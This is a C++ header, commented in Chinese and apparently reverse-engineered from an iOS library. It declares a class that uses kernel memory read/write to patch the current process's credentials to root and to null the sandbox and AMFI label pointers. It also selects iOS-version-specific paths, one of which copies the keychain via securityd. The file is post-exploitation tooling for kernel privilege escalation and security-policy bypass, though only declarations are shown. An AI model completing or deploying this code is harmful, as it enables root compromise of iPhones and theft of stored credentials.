// KernelUcredStealer.h - 内核 ucred 窃取 (权限提升)
// 逆向自 libappcore.dylib (permissions::KernelUcredStealer)
#pragma once
#include "../kernel/IKernelMemory.h"
#include "../kernel/IOffsetProvider.h"
#include "permissions/SecuritydFirstPath.h"

namespace permissions {

// 通过内核读写修改当前进程的 ucred, 提升为 root
class KernelUcredStealer {
public:
    KernelUcredStealer();
    ~KernelUcredStealer();

    // 执行权限提升
    // km: 内核内存读写, offsets: 偏移表
    void Steal(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets);

    // 找到当前进程的 proc_t
    uint64_t FindCurrentProc(kernel::IKernelMemory* km, kernel::IOffsetProvider* offsets);

    // 备份原始 ucred (用于恢复)
    void BackupUcred(kernel::IKernelMemory* km, uint64_t ucred,
                     kernel::IOffsetProvider* offsets);

    // 恢复原始 ucred
    void RestoreUcred(kernel::IKernelMemory* km, uint64_t ucred,
                      kernel::IOffsetProvider* offsets);

    // iOS 17/18 行为分支（样本 libuiopsersvc）:
    //   :2204 "Phase-2: securityd fopen copy FIRST (iOS 17+ securityd-first, skip RO2/setuid)"
    //   :2186 "Cred snapshot (no setuid on iOS 17+): %s"
    //   :2206 "Phase-2: iOS18 minimal helper-only (no in-process CopyKeychain)"
    // 返回:
    //   "legacy"                     iOS 15/16 及以下
    //   "securityd-first"            iOS 17
    //   "ios18-minimal-helper-only"  iOS 18 / 26
    static const char* PreferredPathForVersion(const char* ios_version);

    // 当前设备适用的路径（CurrentVersionString() → BehaviorForVersion）
    static const char* PreferredPathForCurrentDevice();

    // 第 15 轮：iOS 17/18 securityd-first 拷贝路径的阶段判定（SecuritydFirstPath）
    //   能走到 ucred patch 说明内核读写已建立 → 以 exploit_ready=true 的初始状态判定
    //   返回 plan.next / plan.block / plan.reason / plan.evidence_line
    static SecuritydCopyPlan CopyPlanForVersion(const char* ios_version);

    // ---- 第 21 轮：偏移消费统一走 kernel::KernelStructAccessor ----------------
    //   true（默认）= 全部经 kernel::KernelStructAccessor（零偏移 = 未解析 → 不发读请求）
    //   false       = 回退到第 20 轮前的直接 km->Read(ptr + offsets->Xxx()) 写法（可回滚）
    //   见 reports/round21_ucred_stealer_accessor.md
    void SetUseAccessor(bool on) { use_accessor_ = on; }
    bool UseAccessor() const { return use_accessor_; }

    // ---- 第 35 轮：Steal 流程里的 label 清理开关（默认关）------------------
    //   true  = Steal 在 PatchUID / PatchGroups 之后调 PatchLabel(…, 0, 0) 清 cr_label 两个 perpolicy 指针
    //   false = 不碰 label（默认；label 由外部显式 BackupLabel / PatchLabel / RestoreLabel 处理）
    void SetPatchLabel(bool on) { patch_label_ = on; }
    bool PatchLabelOn() const { return patch_label_; }

private:
    // 修改 UID/GID 为 0
    void PatchUID(kernel::IKernelMemory* km, uint64_t ucred, kernel::IOffsetProvider* off);

    // 修改组列表
    void PatchGroups(kernel::IKernelMemory* km, uint64_t ucred, kernel::IOffsetProvider* off);

public:
    // ---- 第 33 轮：消费 KernelStructAccessor::SetLabelSandbox / SetLabelAMFI ----
    //   cr_label 的两个 perpolicy 指针（l_perpolicy[0] sandbox / l_perpolicy[1] AMFI）
    //   BackupLabel  : 读两个 label 指针存备份（label_backed_ = 至少读到一个）
    //   PatchLabel   : 把两个指针写成给定值（0 = 无 label；走 SetLabelSandbox / SetLabelAMFI）
    //   RestoreLabel : 写回备份值（未备份 → 跳过不写）
    void BackupLabel(kernel::IKernelMemory* km, uint64_t ucred,
                     kernel::IOffsetProvider* offsets);
    void PatchLabel(kernel::IKernelMemory* km, uint64_t ucred,
                    kernel::IOffsetProvider* offsets,
                    uint64_t sandbox_label, uint64_t amfi_label);
    void RestoreLabel(kernel::IKernelMemory* km, uint64_t ucred,
                      kernel::IOffsetProvider* offsets);
    uint64_t OrigLabelSandbox() const { return orig_label_sandbox_; }
    uint64_t OrigLabelAMFI() const { return orig_label_amfi_; }
    bool LabelBacked() const { return label_backed_; }

private:
    // 备份数据
    uint32_t orig_uid_;
    uint32_t orig_ruid_;
    uint32_t orig_svuid_;
    uint32_t orig_gid_;
    uint8_t orig_groups_[64];

    // 第 33 轮：cr_label 两个 perpolicy 指针的备份
    uint64_t orig_label_sandbox_;
    uint64_t orig_label_amfi_;
    bool label_backed_;

    // 第 21 轮：偏移消费路径开关（默认走 KernelStructAccessor）
    bool use_accessor_;

    // 第 35 轮：Steal 里是否顺手清 cr_label（默认 false）
    bool patch_label_;
};

} // namespace permissions
